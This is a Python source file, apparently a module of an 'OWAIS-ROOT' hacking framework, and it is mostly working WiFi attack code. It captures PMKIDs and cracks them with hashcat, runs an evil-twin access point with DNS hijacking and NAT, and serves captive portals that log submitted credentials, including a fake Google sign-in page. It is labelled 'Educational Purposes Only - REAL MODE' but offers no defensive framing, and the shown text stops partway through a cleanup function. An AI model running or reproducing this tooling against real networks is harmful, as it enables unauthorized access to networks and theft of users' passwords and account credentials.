"""
Advanced WiFi Hacking Module for OWAIS-ROOT Framework
Educational Purposes Only - REAL MODE
"""

import os
import sys
import time
import json
import threading
import subprocess
import random
import string
from typing import Dict, List, Any, Optional, Tuple, Callable
from datetime import datetime
from collections import defaultdict

try:
    from scapy.all import *
    from scapy.layers.dot11 import *
    from scapy.layers.eap import EAPOL
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    print("Warning: Scapy not available. Some advanced attacks limited.")

from utils.logger import get_logger
from utils.shell import run_command, CommandResult

class AdvancedWiFiHack:
    """Advanced WiFi hacking techniques and attacks - REAL MODE ONLY"""
    
    def __init__(self, config: Dict[str, Any], adapter_manager=None, modules_config=None):
        """Initialize advanced WiFi hacker - REAL MODE"""
        self.config = config
        self.adapter_manager = adapter_manager
        self.modules_config = modules_config or {}
        self.logger = get_logger(__name__)
        
        # Attack state
        self.active_attacks = {}
        self.attack_threads = {}
        self.attack_processes = {}
        
        # Results and logs
        self.attack_results = {}
        self.attack_logs = defaultdict(list)
        
        # REAL Tool paths - verify they exist
        self.tool_paths = self._verify_tools()
        
        # Attack configurations
        self.attack_config = {
            'pmkid': {
                'timeout': 300,
                'enabled': self.tool_paths.get('hcxdumptool') is not None
            },
            'evil_twin': {
                'enabled': all([
                    self.tool_paths.get('hostapd') is not None,
                    self.tool_paths.get('dnsmasq') is not None
                ])
            },
            'wps': {
                'enabled': any([
                    self.tool_paths.get('reaver') is not None,
                    self.tool_paths.get('bully') is not None
                ])
            },
            'beacon_flood': {
                'enabled': any([
                    self.tool_paths.get('mdk3') is not None,
                    self.tool_paths.get('mdk4') is not None
                ])
            },
            'deauth': {
                'enabled': self.tool_paths.get('aireplay-ng') is not None
            },
            'rogue_ap': {
                'enabled': all([
                    self.tool_paths.get('hostapd') is not None,
                    self.tool_paths.get('dnsmasq') is not None,
                    self.tool_paths.get('iptables') is not None
                ])
            }
        }
        
        # Create attack directories
        self._create_directories()
        
        self.logger.info("Advanced WiFi Hacking module initialized - REAL MODE")
        self.logger.info(f"Available tools: {', '.join([k for k, v in self.tool_paths.items() if v])}")
        
    def _verify_tools(self) -> Dict[str, Optional[str]]:
        """Verify all required tools are available - REAL"""
        tools = {
            'aircrack-ng': None,
            'airodump-ng': None,
            'aireplay-ng': None,
            'iwconfig': None,
            'iw': None,
            'airmon-ng': None,
            'hcxdumptool': None,
            'hcxpcaptool': None,
            'reaver': None,
            'bully': None,
            'mdk3': None,
            'mdk4': None,
            'hostapd': None,
            'dnsmasq': None,
            'iptables': None,
            'sysctl': None,
            'wash': None,
            'hashcat': None,
            'python3': None
        }
        
        for tool in tools.keys():
            try:
                result = subprocess.run(['which', tool], 
                                      capture_output=True, 
                                      text=True,
                                      timeout=5)
                if result.returncode == 0:
                    tools[tool] = result.stdout.strip()
                    self.logger.debug(f"✓ {tool}: {tools[tool]}")
                else:
                    self.logger.warning(f"⚠ {tool}: Not found")
            except Exception as e:
                self.logger.warning(f"⚠ {tool}: Check error - {str(e)}")
                
        return tools
        
    def _create_directories(self):
        """Create necessary directories for attacks"""
        directories = [
            'attacks',
            'attacks/pmkid',
            'attacks/evil_twin',
            'attacks/wps',
            'attacks/beacon_flood',
            'attacks/rogue_ap',
            'attacks/logs',
            'captures',
            'wordlists'
        ]
        
        for directory in directories:
            os.makedirs(directory, exist_ok=True)
            
    # ==================== PMKID ATTACK ====================
    
    def pmkid_attack(self, adapter: str, bssid: str, channel: int, 
                    output_file: str = None, timeout: int = None,
                    wordlist: str = None) -> Dict[str, Any]:
        """
        Perform REAL PMKID attack (WPA3/WPA2)
        
        Args:
            adapter: Wireless adapter interface
            bssid: Target BSSID
            channel: Target channel
            output_file: Output file for PMKID hash
            timeout: Attack timeout in seconds
            wordlist: Wordlist for cracking
            
        Returns:
            Attack results dictionary
        """
        if not self.attack_config['pmkid']['enabled']:
            return {
                'success': False, 
                'error': 'PMKID attack disabled - hcxdumptool not found',
                'install': 'sudo apt install hcxtools'
            }
            
        if timeout is None:
            timeout = self.attack_config['pmkid']['timeout']
            
        self.logger.info(f"Starting REAL PMKID attack on {bssid} (channel {channel})")
        
        attack_id = f"pmkid_{bssid.replace(':', '')}_{int(time.time())}"
        self.active_attacks[attack_id] = {
            'type': 'pmkid',
            'bssid': bssid,
            'channel': channel,
            'start_time': datetime.now(),
            'status': 'running',
            'adapter': adapter
        }
        
        # Create attack directory
        attack_dir = f"attacks/pmkid/{attack_id}"
        os.makedirs(attack_dir, exist_ok=True)
        
        if not output_file:
            output_file = os.path.join(attack_dir, f"pmkid_{bssid.replace(':', '')}.pcap")
            
        try:
            # Step 1: Capture PMKID
            self.logger.info(f"Step 1: Capturing PMKID on channel {channel}")
            pmkid_file = self._capture_pmkid_real(adapter, bssid, channel, output_file, timeout, attack_dir)
            
            if not pmkid_file or not os.path.exists(pmkid_file):
                self.active_attacks[attack_id]['status'] = 'failed'
                return {
                    'success': False,
                    'error': 'PMKID capture failed - no PMKID detected',
                    'attack_id': attack_id,
                    'log_dir': attack_dir
                }
                
            # Step 2: Convert to hashcat format
            self.logger.info("Step 2: Converting PMKID to hashcat format")
            hash_file = pmkid_file.replace('.pcap', '.hash')
            success = self._convert_pmkid_to_hash_real(pmkid_file, hash_file)
            
            if not success:
                # Still succeeded in capture, just not conversion
                self.logger.warning("PMKID captured but conversion failed")
                result = {
                    'success': True,
                    'attack_id': attack_id,
                    'type': 'pmkid',
                    'pmkid_captured': True,
                    'pmkid_file': pmkid_file,
                    'converted': False,
                    'message': 'PMKID captured but not converted to hash format',
                    'install_note': 'Install hcxtools for hash conversion: sudo apt install hcxtools'
                }
            else:
                # Step 3: Attempt to crack if wordlist provided
                crack_result = None
                if wordlist and os.path.exists(wordlist):
                    self.logger.info("Step 3: Attempting to crack PMKID hash")
                    crack_result = self._crack_pmkid_hash_real(hash_file, bssid, wordlist, attack_dir)
                
                result = {
                    'success': True,
                    'attack_id': attack_id,
                    'type': 'pmkid',
                    'pmkid_captured': True,
                    'pmkid_file': pmkid_file,
                    'hash_file': hash_file,
                    'converted': True,
                    'crack_result': crack_result,
                    'message': 'PMKID attack completed successfully'
                }
                
            # Save results
            result['log_dir'] = attack_dir
            result['end_time'] = datetime.now().isoformat()
            
            self.attack_results[attack_id] = result
            self.active_attacks[attack_id].update({
                'end_time': datetime.now(),
                'status': 'completed',
                'result': result
            })
            
            # Save to JSON file
            result_file = os.path.join(attack_dir, 'result.json')
            with open(result_file, 'w') as f:
                json.dump(result, f, indent=2, default=str)
                
            return result
            
        except Exception as e:
            self.logger.error(f"PMKID attack error: {str(e)}")
            error_result = {
                'success': False,
                'error': str(e),
                'attack_id': attack_id,
                'log_dir': attack_dir
            }
            
            if attack_id in self.active_attacks:
                self.active_attacks[attack_id].update({
                    'end_time': datetime.now(),
                    'status': 'failed',
                    'error': str(e)
                })
                
            return error_result
            
    def _capture_pmkid_real(self, adapter: str, bssid: str, channel: int,
                          output_file: str, timeout: int, attack_dir: str) -> Optional[str]:
        """Capture PMKID using hcxdumptool - REAL"""
        log_file = os.path.join(attack_dir, 'hcxdumptool.log')
        
        try:
            # Set adapter to monitor mode and channel
            self._set_adapter_channel(adapter, channel)
            
            # Create filter file
            filter_file = os.path.join(attack_dir, 'filter.txt')
            with open(filter_file, 'w') as f:
                f.write(bssid)
                
            # Build hcxdumptool command
            cmd = [
                self.tool_paths['hcxdumptool'],
                '-i', adapter,
                '-o', output_file,
                '--enable_status=1',
                '--filterlist', filter_file,
                '--filtermode=2',
                '--tcp_timeout=5000',
                '--ap_timeout=5000'
            ]
            
            self.logger.info(f"Running hcxdumptool: {' '.join(cmd)}")
            
            with open(log_file, 'w') as log_f:
                # Start process
                process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1,
                    universal_newlines=True
                )
                
                # Store process for potential stopping
                self.attack_processes[f"pmkid_{adapter}"] = process
                
                # Monitor output
                start_time = time.time()
                pmkid_detected = False
                
                for line in iter(process.stdout.readline, ''):
                    log_f.write(line)
                    log_f.flush()
                    
                    self.logger.debug(f"hcxdumptool: {line.strip()}")
                    
                    if 'PMKID' in line.upper():
                        pmkid_detected = True
                        self.logger.info("✓ PMKID detected!")
                        break
                        
                    if time.time() - start_time > timeout:
                        self.logger.warning(f"Timeout reached after {timeout} seconds")
                        break
                        
                # Stop process
                process.terminate()
                try:
                    process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    process.kill()
                    
            # Cleanup filter file
            if os.path.exists(filter_file):
                os.remove(filter_file)
                
            if pmkid_detected and os.path.exists(output_file):
                file_size = os.path.getsize(output_file)
                self.logger.info(f"PMKID captured: {output_file} ({file_size} bytes)")
                return output_file
            else:
                self.logger.warning("No PMKID captured")
                if os.path.exists(output_file):
                    self.logger.info(f"File exists but may not contain PMKID: {output_file}")
                    
        except Exception as e:
            self.logger.error(f"PMKID capture error: {str(e)}")
            
        return None
        
    def _convert_pmkid_to_hash_real(self, pcap_file: str, hash_file: str) -> bool:
        """Convert PMKID pcap to hashcat format - REAL"""
        if not self.tool_paths.get('hcxpcaptool'):
            self.logger.warning("hcxpcaptool not available for conversion")
            return False
            
        try:
            cmd = [self.tool_paths['hcxpcaptool'], '-z', hash_file, pcap_file]
            self.logger.info(f"Converting PMKID: {' '.join(cmd)}")
            
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
            
            if result.returncode == 0 and os.path.exists(hash_file):
                with open(hash_file, 'r') as f:
                    content = f.read().strip()
                    
                if content:
                    self.logger.info(f"PMKID converted to hash: {hash_file}")
                    return True
            else:
                self.logger.error(f"Conversion failed: {result.stderr}")
                
        except Exception as e:
            self.logger.error(f"PMKID conversion error: {str(e)}")
            
        return False
        
    def _crack_pmkid_hash_real(self, hash_file: str, bssid: str, 
                             wordlist: str, attack_dir: str) -> Dict[str, Any]:
        """Attempt to crack PMKID hash with hashcat - REAL"""
        if not self.tool_paths.get('hashcat'):
            return {
                'success': False,
                'error': 'hashcat not available',
                'install': 'sudo apt install hashcat'
            }
            
        result = {
            'success': False,
            'password': None,
            'attempts': 0,
            'time_taken': 0,
            'cracked': False
        }
        
        log_file = os.path.join(attack_dir, 'hashcat.log')
        
        try:
            cmd = [
                self.tool_paths['hashcat'],
                '-m', '16800',  # PMKID mode
                hash_file,
                wordlist,
                '--force',
                '--status',
                '--status-timer', '1',
                '-o', os.path.join(attack_dir, 'cracked.txt')
            ]
            
            self.logger.info(f"Running hashcat: {' '.join(cmd)}")
            
            start_time = time.time()
            
            with open(log_file, 'w') as log_f:
                process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1,
                    universal_newlines=True
                )
                
                # Monitor progress
                cracked = False
                for line in iter(process.stdout.readline, ''):
                    log_f.write(line)
                    log_f.flush()
                    
                    if 'Cracked' in line:
                        cracked = True
                        # Parse password
                        parts = line.split(':')
                        if len(parts) >= 3:
                            result['password'] = parts[2].strip()
                            result['success'] = True
                            result['cracked'] = True
                            self.logger.info(f"✓ Password cracked: {result['password']}")
                            
                    # Parse attempts
                    if 'Recovered' in line and '/' in line:
                        try:
                            parts = line.split()
                            for part in parts:
                                if '/' in part:
                                    current, total = part.split('/')
                                    result['attempts'] = int(current.replace(',', ''))
                                    break
                        except:
                            pass
                            
                process.wait()
                
            result['time_taken'] = time.time() - start_time
            
            # Check for cracked file
            cracked_file = os.path.join(attack_dir, 'cracked.txt')
            if os.path.exists(cracked_file) and not result['password']:
                try:
                    with open(cracked_file, 'r') as f:
                        content = f.read().strip()
                        if content:
                            parts = content.split(':')
                            if len(parts) >= 2:
                                result['password'] = parts[1].strip()
                                result['success'] = True
                                result['cracked'] = True
                except:
                    pass
                    
        except Exception as e:
            self.logger.error(f"PMKID cracking error: {str(e)}")
            result['error'] = str(e)
            
        return result
        
    # ==================== EVIL TWIN / ROGUE AP ATTACK ====================
    
    def evil_twin_attack(self, adapter: str, target_ssid: str, target_bssid: str = None,
                        channel: int = 6, portal_type: str = 'basic',
                        internet_interface: str = 'eth0') -> Dict[str, Any]:
        """
        Perform REAL Evil Twin / Rogue AP attack
        
        Args:
            adapter: Wireless adapter for AP
            target_ssid: SSID to impersonate
            target_bssid: BSSID to impersonate (optional)
            channel: Channel to use
            portal_type: Type of captive portal (basic, login, phishing)
            internet_interface: Internet interface for NAT
            
        Returns:
            Attack results dictionary
        """
        if not self.attack_config['evil_twin']['enabled']:
            return {
                'success': False,
                'error': 'Evil Twin attack disabled - hostapd or dnsmasq not found',
                'install': 'sudo apt install hostapd dnsmasq'
            }
            
        self.logger.info(f"Starting REAL Evil Twin attack: {target_ssid}")
        
        attack_id = f"eviltwin_{target_ssid.replace(' ', '_')}_{int(time.time())}"
        attack_dir = f"attacks/evil_twin/{attack_id}"
        os.makedirs(attack_dir, exist_ok=True)
        
        self.active_attacks[attack_id] = {
            'type': 'evil_twin',
            'target_ssid': target_ssid,
            'target_bssid': target_bssid,
            'channel': channel,
            'start_time': datetime.now(),
            'status': 'running',
            'adapter': adapter,
            'attack_dir': attack_dir
        }
        
        try:
            # Step 1: Configure hostapd
            self.logger.info("Step 1: Configuring hostapd")
            hostapd_conf = self._create_hostapd_config_real(
                adapter, target_ssid, target_bssid, channel, attack_dir
            )
            
            # Step 2: Configure dnsmasq
            self.logger.info("Step 2: Configuring dnsmasq")
            dnsmasq_conf = self._create_dnsmasq_config_real(adapter, attack_dir)
            
            # Step 3: Create captive portal
            self.logger.info("Step 3: Creating captive portal")
            portal_dir = self._create_captive_portal_real(portal_type, attack_dir)
            
            # Step 4: Set up networking and NAT
            self.logger.info("Step 4: Setting up networking")
            network_success = self._setup_evil_twin_network_real(
                adapter, internet_interface, attack_dir
            )
            
            if not network_success:
                raise Exception("Network setup failed")
                
            # Step 5: Start services
            self.logger.info("Step 5: Starting services")
            services = self._start_evil_twin_services_real(
                hostapd_conf, dnsmasq_conf, portal_dir, attack_dir
            )
            
            # Store service PIDs for stopping
            self.attack_processes[f"eviltwin_{attack_id}"] = services
            
            # Start monitoring thread
            monitor_thread = threading.Thread(
                target=self._monitor_evil_twin_real,
                args=(attack_id, services, attack_dir),
                daemon=True
            )
            monitor_thread.start()
            self.attack_threads[attack_id] = monitor_thread
            
            result = {
                'success': True,
                'attack_id': attack_id,
                'type': 'evil_twin',
                'target_ssid': target_ssid,
                'target_bssid': target_bssid,
                'channel': channel,
                'portal_type': portal_type,
                'portal_url': 'http://192.168.1.1',
                'ap_ip': '192.168.1.1',
                'dhcp_range': '192.168.1.100-192.168.1.200',
                'attack_dir': attack_dir,
                'services': list(services.keys()),
                'message': f'Evil Twin running for {target_ssid} on channel {channel}',
                'stop_command': f'/api/v1/attack/stop/{attack_id}'
            }
            
            self.attack_results[attack_id] = result
            self.active_attacks[attack_id]['result'] = result
            
            # Save config
            config_file = os.path.join(attack_dir, 'config.json')
            with open(config_file, 'w') as f:
                json.dump(result, f, indent=2, default=str)
                
            return result
            
        except Exception as e:
            self.logger.error(f"Evil Twin attack error: {str(e)}")
            
            # Cleanup on error
            self._stop_evil_twin_services_real(attack_id)
            
            error_result = {
                'success': False,
                'error': str(e),
                'attack_id': attack_id,
                'attack_dir': attack_dir
            }
            
            if attack_id in self.active_attacks:
                self.active_attacks[attack_id].update({
                    'end_time': datetime.now(),
                    'status': 'failed',
                    'error': str(e)
                })
                
            return error_result
            
    def _create_hostapd_config_real(self, adapter: str, ssid: str, bssid: str,
                                   channel: int, attack_dir: str) -> str:
        """Create hostapd configuration for Evil Twin - REAL"""
        config_file = os.path.join(attack_dir, 'hostapd.conf')
        
        config = [
            f"interface={adapter}",
            "driver=nl80211",
            f"ssid={ssid}",
            f"channel={channel}",
            "hw_mode=g",
            "ieee80211n=1",
            "wmm_enabled=1",
            "ht_capab=[HT40][SHORT-GI-20][DSSS_CCK-40]",
            "macaddr_acl=0",
            "auth_algs=1",
            "ignore_broadcast_ssid=0",
            "wpa=0",  # Open network
        ]
        
        if bssid:
            # Try to spoof BSSID (may require MAC change)
            config.append(f"bssid={bssid}")
            
        with open(config_file, 'w') as f:
            f.write('\n'.join(config))
            
        return config_file
        
    def _create_dnsmasq_config_real(self, adapter: str, attack_dir: str) -> str:
        """Create dnsmasq configuration - REAL"""
        config_file = os.path.join(attack_dir, 'dnsmasq.conf')
        
        config = [
            f"interface={adapter}",
            "dhcp-range=192.168.1.100,192.168.1.200,255.255.255.0,12h",
            "dhcp-option=3,192.168.1.1",
            "dhcp-option=6,192.168.1.1",
            "address=/#/192.168.1.1",
            "log-queries",
            "log-dhcp",
            "log-facility=/var/log/dnsmasq.log"
        ]
        
        with open(config_file, 'w') as f:
            f.write('\n'.join(config))
            
        return config_file
        
    def _create_captive_portal_real(self, portal_type: str, attack_dir: str) -> str:
        """Create captive portal - REAL"""
        portal_dir = os.path.join(attack_dir, 'portal')
        os.makedirs(portal_dir, exist_ok=True)
        
        # Create HTML portal
        if portal_type == 'login':
            html_content = self._create_login_portal()
        elif portal_type == 'phishing':
            html_content = self._create_phishing_portal()
        else:  # basic
            html_content = self._create_basic_portal()
            
        index_file = os.path.join(portal_dir, 'index.html')
        with open(index_file, 'w') as f:
            f.write(html_content)
            
        # Create portal script to capture credentials
        script_file = os.path.join(portal_dir, 'capture.py')
        script_content = '''
#!/usr/bin/env python3
"""
Captive portal credential capture script
"""
import os
import json
from datetime import datetime
from http.server import HTTPServer, BaseHTTPRequestHandler

class PortalHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            with open('index.html', 'r') as f:
                self.wfile.write(f.read().encode())
        else:
            self.send_response(404)
            self.end_headers()
            
    def do_POST(self):
        if self.path == '/login':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            
            # Parse credentials
            credentials = {}
            for pair in post_data.split('&'):
                if '=' in pair:
                    key, value = pair.split('=', 1)
                    credentials[key] = value
            
            # Log credentials
            log_entry = {
                'timestamp': datetime.now().isoformat(),
                'credentials': credentials,
                'ip': self.client_address[0],
                'user_agent': self.headers.get('User-Agent', 'Unknown')
            }
            
            log_file = 'captured_credentials.json'
            if os.path.exists(log_file):
                with open(log_file, 'r') as f:
                    logs = json.load(f)
            else:
                logs = []
                
            logs.append(log_entry)
            
            with open(log_file, 'w') as f:
                json.dump(logs, f, indent=2)
            
            # Redirect to "success" page
            self.send_response(302)
            self.send_header('Location', '/success')
            self.end_headers()
            
        elif self.path == '/success':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(b'<html><body><h1>Connected Successfully!</h1></body></html>')
        else:
            self.send_response(404)
            self.end_headers()
            
def run_server():
    server = HTTPServer(('192.168.1.1', 80), PortalHandler)
    print("Portal server running on 192.168.1.1:80")
    server.serve_forever()

if __name__ == '__main__':
    run_server()
'''
        
        with open(script_file, 'w') as f:
            f.write(script_content)
            
        os.chmod(script_file, 0o755)
        
        return portal_dir
        
    def _create_basic_portal(self) -> str:
        """Create basic captive portal HTML"""
        return '''<!DOCTYPE html>
<html>
<head>
    <title>WiFi Login Required</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 40px; text-align: center; }
        .login-box { background: #f5f5f5; padding: 30px; display: inline-block; border-radius: 10px; }
        input { padding: 10px; margin: 10px; width: 200px; }
        button { padding: 10px 20px; background: #4CAF50; color: white; border: none; cursor: pointer; }
    </style>
</head>
<body>
    <div class="login-box">
        <h2>🔒 WiFi Network Login</h2>
        <p>Please enter your credentials to access the network</p>
        <form action="/login" method="POST">
            <input type="text" name="username" placeholder="Username" required><br>
            <input type="password" name="password" placeholder="Password" required><br>
            <button type="submit">Connect to WiFi</button>
        </form>
    </div>
</body>
</html>'''
        
    def _create_login_portal(self) -> str:
        """Create login portal HTML"""
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Secure WiFi Login</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; 
               margin: 0; padding: 0; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); 
               height: 100vh; display: flex; justify-content: center; align-items: center; }
        .login-container { background: white; padding: 40px; border-radius: 15px; box-shadow: 0 20px 60px rgba(0,0,0,0.3); }
        h2 { color: #333; text-align: center; margin-bottom: 30px; }
        .form-group { margin-bottom: 20px; }
        label { display: block; margin-bottom: 5px; color: #666; }
        input { width: 100%; padding: 12px; border: 1px solid #ddd; border-radius: 5px; font-size: 16px; }
        button { width: 100%; padding: 12px; background: #4CAF50; color: white; border: none; 
                 border-radius: 5px; font-size: 16px; cursor: pointer; }
        button:hover { background: #45a049; }
        .logo { text-align: center; margin-bottom: 20px; font-size: 24px; color: #4CAF50; }
    </style>
</head>
<body>
    <div class="login-container">
        <div class="logo">🔐 Secure WiFi</div>
        <h2>Network Authentication Required</h2>
        <form action="/login" method="POST">
            <div class="form-group">
                <label for="email">Email Address</label>
                <input type="email" id="email" name="email" placeholder="user@example.com" required>
            </div>
            <div class="form-group">
                <label for="password">Password</label>
                <input type="password" id="password" name="password" placeholder="Enter your password" required>
            </div>
            <div class="form-group">
                <label for="remember">
                    <input type="checkbox" id="remember" name="remember"> Remember me
                </label>
            </div>
            <button type="submit">Connect to Secure WiFi</button>
        </form>
        <p style="text-align: center; margin-top: 20px; color: #666; font-size: 12px;">
            By connecting, you agree to our Terms of Service
        </p>
    </div>
</body>
</html>'''
        
    def _create_phishing_portal(self) -> str:
        """Create phishing portal HTML"""
        return '''<!DOCTYPE html>
<html>
<head>
    <title>Google WiFi - Login</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 0; background: #f1f1f1; }
        .header { background: #4285f4; color: white; padding: 20px; text-align: center; }
        .login-box { max-width: 400px; margin: 50px auto; background: white; padding: 40px; border-radius: 8px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .google-logo { text-align: center; margin-bottom: 30px; }
        .google-logo img { width: 100px; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; }
        button { width: 100%; padding: 12px; background: #4285f4; color: white; border: none; border-radius: 4px; cursor: pointer; }
        button:hover { background: #357ae8; }
        .footer { text-align: center; margin-top: 30px; color: #666; font-size: 12px; }
        .language-selector { text-align: center; margin-bottom: 20px; }
    </style>
</head>
<body>
    <div class="header">
        <h1>Google WiFi</h1>
        <p>Secure, fast wireless for your home</p>
    </div>
    
    <div class="login-box">
        <div class="google-logo">
            <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google">
        </div>
        
        <div class="language-selector">
            <select>
                <option>English (United States)</option>
                <option>Español</option>
                <option>Français</option>
            </select>
        </div>
        
        <h2 style="text-align: center;">Sign in to Google WiFi</h2>
        <p style="text-align: center; color: #666;">Enter your Google Account credentials</p>
        
        <form action="/login" method="POST">
            <input type="email" name="google_email" placeholder="Email or phone" required>
            <input type="password" name="google_password" placeholder="Enter your password" required>
            
            <div style="margin: 20px 0;">
                <label>
                    <input type="checkbox" name="stay_signed_in"> Stay signed in
                </label>
            </div>
            
            <button type="submit">Sign in</button>
        </form>
        
        <div class="footer">
            <p><a href="#" style="color: #4285f4;">Forgot password?</a></p>
            <p><a href="#" style="color: #4285f4;">Create account</a></p>
            <p>© 2024 Google WiFi. All rights reserved.</p>
        </div>
    </div>
</body>
</html>'''
        
    def _setup_evil_twin_network_real(self, ap_adapter: str, internet_adapter: str, 
                                    attack_dir: str) -> bool:
        """Set up networking for Evil Twin - REAL"""
        try:
            # Configure AP interface
            self.logger.info(f"Configuring {ap_adapter} with IP 192.168.1.1")
            commands = [
                f"sudo ip link set {ap_adapter} down",
                f"sudo ip addr flush dev {ap_adapter}",
                f"sudo ip addr add 192.168.1.1/24 dev {ap_adapter}",
                f"sudo ip link set {ap_adapter} up"
            ]
            
            for cmd in commands:
                subprocess.run(cmd, shell=True, capture_output=True, timeout=10)
                
            # Enable IP forwarding
            self.logger.info("Enabling IP forwarding")
            subprocess.run("sudo sysctl -w net.ipv4.ip_forward=1", shell=True, timeout=5)
            
            # Configure iptables for NAT
            self.logger.info("Configuring iptables for NAT")
            iptables_rules = [
                f"sudo iptables -t nat -A POSTROUTING -o {internet_adapter} -j MASQUERADE",
                f"sudo iptables -A FORWARD -i {ap_adapter} -o {internet_adapter} -j ACCEPT",
                f"sudo iptables -A FORWARD -i {internet_adapter} -o {ap_adapter} -m state --state RELATED,ESTABLISHED -j ACCEPT"
            ]
            
            for rule in iptables_rules:
                subprocess.run(rule, shell=True, capture_output=True, timeout=5)
                
            # Save iptables rules
            rules_file = os.path.join(attack_dir, 'iptables_rules.txt')
            subprocess.run(f"sudo iptables-save > {rules_file}", shell=True, timeout=5)
            
            self.logger.info("Network configuration complete")
            return True
            
        except Exception as e:
            self.logger.error(f"Network setup error: {str(e)}")
            return False
            
    def _start_evil_twin_services_real(self, hostapd_conf: str, dnsmasq_conf: str,
                                     portal_dir: str, attack_dir: str) -> Dict[str, Any]:
        """Start Evil Twin services - REAL"""
        services = {}
        
        try:
            # Start dnsmasq
            self.logger.info("Starting dnsmasq...")
            dnsmasq_log = os.path.join(attack_dir, 'dnsmasq.log')
            dnsmasq_cmd = f"sudo {self.tool_paths['dnsmasq']} -C {dnsmasq_conf} --log-queries"
            
            with open(dnsmasq_log, 'w') as log_f:
                dnsmasq_proc = subprocess.Popen(
                    dnsmasq_cmd.split(),
                    stdout=log_f,
                    stderr=subprocess.STDOUT,
                    text=True
                )
                services['dnsmasq'] = dnsmasq_proc
                
            time.sleep(2)  # Wait for dnsmasq to start
            
            # Start hostapd
            self.logger.info("Starting hostapd...")
            hostapd_log = os.path.join(attack_dir, 'hostapd.log')
            hostapd_cmd = f"sudo {self.tool_paths['hostapd']} {hostapd_conf}"
            
            with open(hostapd_log, 'w') as log_f:
                hostapd_proc = subprocess.Popen(
                    hostapd_cmd.split(),
                    stdout=log_f,
                    stderr=subprocess.STDOUT,
                    text=True
                )
                services['hostapd'] = hostapd_proc
                
            time.sleep(2)  # Wait for hostapd to start
            
            # Start portal server
            self.logger.info("Starting portal server...")
            portal_log = os.path.join(attack_dir, 'portal.log')
            portal_script = os.path.join(portal_dir, 'capture.py')
            
            # Change to portal directory
            original_dir = os.getcwd()
            os.chdir(portal_dir)
            
            portal_proc = subprocess.Popen(
                ['sudo', 'python3', portal_script],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True
            )
            services['portal'] = portal_proc
            
            # Change back to original directory
            os.chdir(original_dir)
            
            # Write portal output to log
            def log_portal_output():
                with open(portal_log, 'w') as f:
                    while True:
                        line = portal_proc.stdout.readline()
                        if not line:
                            break
                        f.write(line)
                        f.flush()
                        
            portal_log_thread = threading.Thread(target=log_portal_output, daemon=True)
            portal_log_thread.start()
            services['portal_log_thread'] = portal_log_thread
            
            self.logger.info("Evil Twin services started successfully")
            return services
            
        except Exception as e:
            self.logger.error(f"Service start error: {str(e)}")
            # Cleanup on error
            self._stop_evil_twin_services_real('temp')
            raise
            
    def _monitor_evil_twin_real(self, attack_id: str, services: Dict[str, Any], attack_dir: str):
        """Monitor Evil Twin attack - REAL"""
        try:
            # Monitor DHCP leases
            dhcp_leases = os.path.join(attack_dir, 'dnsmasq.leases')
            credentials_file = os.path.join(attack_dir, 'portal', 'captured_credentials.json')
            
            self.logger.info(f"Starting Evil Twin monitor for {attack_id}")
            
            while attack_id in self.active_attacks:
                # Check for new DHCP leases
                if os.path.exists(dhcp_leases):
                    with open(dhcp_leases, 'r') as f:
                        leases = f.read().strip()
                        
                    if leases:
                        lease_lines = leases.split('\n')
                        for line in lease_lines:
                            if line.strip():
                                self.attack_logs[attack_id].append({
                                    'timestamp': datetime.now().isoformat(),
                                    'event': 'dhcp_lease',
                                    'data': line.strip()
                                })
                                
                # Check for captured credentials
                if os.path.exists(credentials_file):
                    try:
                        with open(credentials_file, 'r') as f:
                            credentials = json.load(f)
                            
                        if credentials and len(credentials) > len(self.attack_logs.get(attack_id, [])):
                            new_creds = credentials[-1]  # Get latest
                            self.attack_logs[attack_id].append({
                                'timestamp': datetime.now().isoformat(),
                                'event': 'credentials_captured',
                                'data': new_creds
                            })
                            self.logger.info(f"✓ Credentials captured: {new_creds.get('credentials', {})}")
                    except:
                        pass
                        
                # Check if services are still running
                for service_name, proc in services.items():
                    if isinstance(proc, subprocess.Popen) and proc.poll() is not None:
                        self.logger.warning(f"Service {service_name} died")
                        if attack_id in self.active_attacks:
                            self.active_attacks[attack_id]['status'] = 'warning'
                            
                time.sleep(5)
                
        except Exception as e:
            self.logger.error(f"Evil Twin monitor error: {str(e)}")
            
    def _stop_evil_twin_services_real(self, attack_id: str):
        """Stop Evil Twin services - REAL"""
        if f"eviltwin_{attack_id}" in self.attack_processes:
            services = self.attack_processes[f"eviltwin_{attack_id}"]
            
            try:
                # Stop hostapd
                if 'hostapd' in services:
                    services['hostapd'].terminate()
                    try:
                        services['hostapd'].wait(timeout=5)
                    except:
                        services['hostapd'].kill()
                        
                # Stop dnsmasq
                if 'dnsmasq' in services:
                    services['dnsmasq'].terminate()
                    try:
                        services['dnsmasq'].wait(timeout=5)
                    except:
                        services['dnsmasq'].kill()
                        
                # Stop portal
                if 'portal' in services:
                    services['portal'].terminate()
                    try:
                        services['portal'].wait(timeout=5)
                    except:
                        services['portal'].kill()
                        
                # Clean iptables
                subprocess.run("sudo iptables -t nat -F", shell=True, timeout=5)
                subprocess.run("sudo iptables -F", shell=True, timeout=5)
                
                # Disable IP forwarding
                subprocess.run("sudo sysctl -w net.ipv4.ip_forward=0", shell=True, timeout=5)
                
